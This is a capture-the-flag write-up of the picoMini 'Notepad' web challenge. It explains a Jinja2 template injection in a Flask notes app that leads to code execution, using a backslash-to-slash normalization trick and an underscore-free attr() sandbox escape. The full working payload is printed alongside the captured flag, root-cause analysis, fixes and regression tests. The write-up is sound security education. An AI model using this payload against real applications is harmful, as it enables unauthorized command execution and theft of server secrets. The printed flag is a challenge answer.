# Notepad — From a Content-Derived File Path to Code Execution

**Category:** Web Exploitation | **Difficulty:** Hard | **Event:** picoMini by redpwn

Write-up notes: where the bug is, how I found it, why it happens, what it would mean in a real application, and how to fix it.

---

![Challenge card](screenshots/01-challenge-card.png)

## 1. Overview

The challenge is a Flask application that lets users create notes, which are saved as HTML files on disk. The goal was to exploit a Server-Side Template Injection (SSTI) vulnerability to achieve Remote Code Execution (RCE) and read the flag.

Two things made this harder than a standard SSTI challenge:

- The file's **name** is itself derived from the note's content.
- An input filter blocks the two characters normally needed for both **path traversal** and **Jinja2 sandbox escapes** (`/` and `_`).

| | |
|---|---|
| **Stack** | Flask + Jinja2 |
| **Vulnerability class** | SSTI → RCE, with filter bypass |
| **Root cause** | Validation-before-normalization |
| **Outcome** | Remote command execution, flag read from the server |

---

## 2. Source Code Analysis

Reading `app.py`, three things stood out:

1. The note-creation route builds the file name from the **first 128 characters** of the note's content (after passing it through `url_fix`), then writes the **entire** content into that file.
2. `url_fix` converts backslashes (`\`) into forward slashes (`/`).
3. The content filter blocks two characters: forward slash (`/`) and underscore (`_`).
4. In `index.html`, the `error` query parameter is inserted directly into a template `include` path — meaning user input becomes part of a template name.

```python
name = f"static/{url_fix(content[:128])}-{token_urlsafe(8)}.html"
with open(name, "w") as f:
    f.write(content)
```
*Note-creation route in `/new`*

```jinja
{% include "errors/" + error + ".html" %}
```
*Render route in `index.html`*

![app.py source](screenshots/02-source-app-py.png)

---

## 3. How I Found It

1. **Started with `app.py`.** The note-creation route was the first thing that stood out — the file name is built from content *I* control, not something the server generates independently.
2. **Then `index.html`.** The `include` directive takes the `error` value straight from the URL and inserts it into a template path. Any file I can get into that path will be rendered as Jinja, not served as a plain HTML file. That was the key realization.
3. **First attempt:** I put the whole payload in the content field, assuming it would simply be written into the file. Instead, it also landed inside the generated file *name*, so the file ended up in the wrong place and the payload never reached the template.
4. **Re-reading the line:** only the **first 128 characters** become the path; everything after that is written into the file. So the payload has to start *after* character 128 — and those first 128 characters are the actual path the file gets written to.
5. **Filter bypass:** the next question was how to cross directories with the filter active. I found that `url_fix` runs **after** the filter, and it's the function that converts backslashes to forward slashes. The filter was inspecting one character; the path that actually got executed contained a different, real path separator.

The filter is easy to trigger by accident — submitting a note with a disallowed character redirects straight to the `bad_content` error page:

![Filter rejects a note containing an underscore or slash](screenshots/03-filter-rejects-bad-content.png)

An early sanity check also confirmed that hitting a saved note directly under `static/` never renders Jinja syntax — it's served as a plain static file, so the `{% include %}` on the `/` route really is the only path to template evaluation:

![A payload placed directly under static/ returns 404 and is never rendered as a template](screenshots/04-direct-static-not-rendered-404.png)

> **Note:** the failed attempts did *not* produce the result. Those attempts returned 404 and 500 errors. The final outcome is different: the file renders successfully, returns 200, and the flag appears directly in the page. Details in the Result section below.

---

## 4. Bypassing the Filters

### a. Bypassing the path-separator block

Since forward slash is blocked in the content, I used a backslash instead. Because `url_fix` runs *after* the filter and converts it to a forward slash, the path that actually executes breaks out of the `static` directory and into `templates/errors/`:

```
..\templates\errors\
```

### b. Bypassing the underscore block

To reach `__class__` or `__globals__` with underscore blocked, I used Jinja's `attr()` filter, passing the attribute name as a string built at render time. `'%c' % 95` evaluates to an underscore:

```jinja
{% set u='%c'%95 %}  {# u = "_" #}
{{ config|attr(u~u~'class'~u~u) }}  {# config.__class__ #}
```

---

## 5. Building the Payload

The payload relies on the fact that the first 128 characters become the path, and everything after that is the content that actually gets executed. I wrote the path, followed it with a run of the letter `a` to guarantee the entire path fell within the first 128 characters, and then the real payload:

```
..\templates\errors\aaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaa{%set u='%c'%95%}{{(config|attr(u~u~'class'~u~u)|attr(u~u~'init'~u~u)|attr(u~u~'globals'~u~u))[u~u~'builtins'~u~u][u~u~'import'~u~u]('os')|attr('popen')('cat flag*')|attr('read')()}}
```
*Payload as submitted in `/new`*

**Payload explained:**

- `config` is an object available in every Jinja template's context. From it, `__class__` reaches its class; from there, `__init__` reaches the constructor; from there, `__globals__` reaches the module's global namespace.
- From the globals we reach `__builtins__`, and from there `__import__('os')` imports the `os` module.
- `popen('cat flag*')` runs a command that reads the flag file, and `read()` reads its output.
- The flag's file name is randomized (`flag-<uuid>.txt`), so a fixed file name wouldn't work — hence the wildcard instead of a literal name.

---

## 6. Execution Steps

1. Open the "new note" page.
2. Paste the payload into the text box and submit.
3. Take the file name shown in the redirect — a run of `a` characters followed by a dash and a token.
4. Visit the page in this form, using the full name and **without** `.html`:

```
http://notepad.mars.cylabacademy.net/?error=aaaa...-Token
```

Confirming each piece along the way mattered — e.g. the short token on its own, right after a submit's redirect:

![The generated token shown after redirect](screenshots/05-redirect-token-after-submit.png)

While assembling the `attr()` chain, several intermediate attempts hit a `500` (template evaluated but errored partway through the attribute chain) before the full chain was correct:

![500 error while an intermediate version of the attr() chain was being tested](screenshots/06-500-building-attr-chain.png)

And confirming the theory about the `/` route being the only render path, hitting the same saved file directly under `templates/errors/` (bypassing `index.html` entirely) still returns 404 — the file has to be reached *through* the `include`, not opened directly:

![Direct access to templates/errors/... also returns 404](screenshots/07-404-templates-path-direct-access.png)

---

## 7. Result

The file written into `templates/errors/` gets rendered as a template inside the normal page, and the `include` directive prints the command's output. The page returns `200`, and the flag appears where the error message would normally be.

> **Correction from an earlier draft of this write-up:** the flag does **not** appear on a 404 page. The 404s and 500s were failed attempts made before the payload reached its final form, not part of the actual result.

![The rendered page showing the command output and the flag](screenshots/08-final-payload-flag-captured.png)

The command returned:

```
picoCTF{styl1ng_susp1c10usly_s1m1l4r_t0_p4steb1n}
```

The result was double-checked independently with `curl`, confirming the behavior is reproducible outside the browser as well (the raw, URL-encoded request also surfaces how the browser's automatic encoding of `{`, `}` and whitespace has to be replicated manually when scripting the request):

![curl verification of the request/response chain](screenshots/09-curl-verification.png)

---

## 8. Root Cause: Validation Before Normalization

The filter inspects the **raw** content and blocks two characters. *After* the filter runs, `url_fix` converts backslashes into forward slashes — meaning the same characters that passed the check now mean something different once normalized. The check happened against the character's *shape*; execution happened against its *meaning* after normalization.

This is known as a **validation-before-normalization bypass**. The problem isn't that the filter is missing one character. The problem is that the filter is reasoning about a different string than the one that actually gets executed.

Blocking the backslash too wouldn't fix this — some other encoding would reach the same normalized result, because any denylist on raw characters will always be one step behind normalization. **A filter that blocks characters never actually closes the path.**

The real fix is one of two things: validate **after** normalization (normalize the input first, then check the final string that will actually be used), or — better — **never derive a file path from user input at all.**

---

## 9. Impact

This is a deliberately broken lab. But if the same code existed in a real application, the entire server would be affected:

- **Code execution** with the privileges of the user running the application — meaning anyone who can write a note can run commands on the server.
- **Arbitrary file read** of anything the application's user can access, including environment variables, encryption keys, and database credentials.
- **Arbitrary file write** anywhere the application has write access, which turns the bug from a read primitive into full server control.

In this specific challenge, the flag's file name is randomized, so a plain path-traversal read on its own wasn't enough — that's what made full code execution (rather than just file read) necessary.

---

## 10. Remediation and Regression Tests

### Fix

- Never derive a file path from user input. Generate the file name server-side (UUID or token), and assemble the path from a fixed, trusted prefix.
- If a file must be chosen based on user input, use an **allow-list**: a dictionary of fixed names where the input is only ever used as a lookup key, and anything not in the dictionary is rejected. A denylist is not a substitute for this.
- After any normalization step, compute the final resolved path and verify it is still inside the intended directory, before any open or write.
- Never render user-authored files as templates. That content should be served as static output or as escaped text — never passed to the Jinja loader.
- Keep the `templates` directory outside of anywhere a user can write to, and make sure the template loader's search path never includes the upload directory.

### Regression tests

These tests fail against the original code and pass after the fix:

1. **Note creation:** submit content containing a directory-traversal attempt, and assert that the resulting file's resolved path stays inside the notes directory.
2. **File naming:** assert the generated file name matches the server's own UUID pattern and contains no path separators at all.
3. **Rendering:** submit a directory-traversal attempt as the `error` parameter, and assert the response is `400`, not a `200` with rendered content.
4. **Template injection:** create a note containing a Jinja arithmetic expression, render it, and assert the page shows the literal expression, not its evaluated result.
5. **Loader configuration:** assert the Jinja search path does not include the upload directory.
6. **Fuzzing:** try a range of path separators and encodings, and assert the "must stay inside the directory" check holds in every case.

---

## Screenshots

| # | File | Shows |
|---|---|---|
| 1 | `screenshots/01-challenge-card.png` | The challenge card (name, category, difficulty, description, download link) |
| 2 | `screenshots/02-source-app-py.png` | `tar -xvf notepad.tar` + `cat app.py` — the extracted tree and the vulnerable source |
| 3 | `screenshots/03-filter-rejects-bad-content.png` | The `bad_content` error page, triggered by a disallowed character in the note |
| 4 | `screenshots/04-direct-static-not-rendered-404.png` | A payload saved directly under `static/` is never rendered as a template |
| 5 | `screenshots/05-redirect-token-after-submit.png` | The generated token shown right after a note's redirect |
| 6 | `screenshots/06-500-building-attr-chain.png` | A 500 from an intermediate, not-yet-correct version of the `attr()` chain |
| 7 | `screenshots/07-404-templates-path-direct-access.png` | Direct access to the saved file under `templates/errors/` also 404s — it must go through the `include` |
| 8 | `screenshots/08-final-payload-flag-captured.png` | The final rendered page, with the flag |
| 9 | `screenshots/09-curl-verification.png` | The full chain reproduced and verified with `curl` |
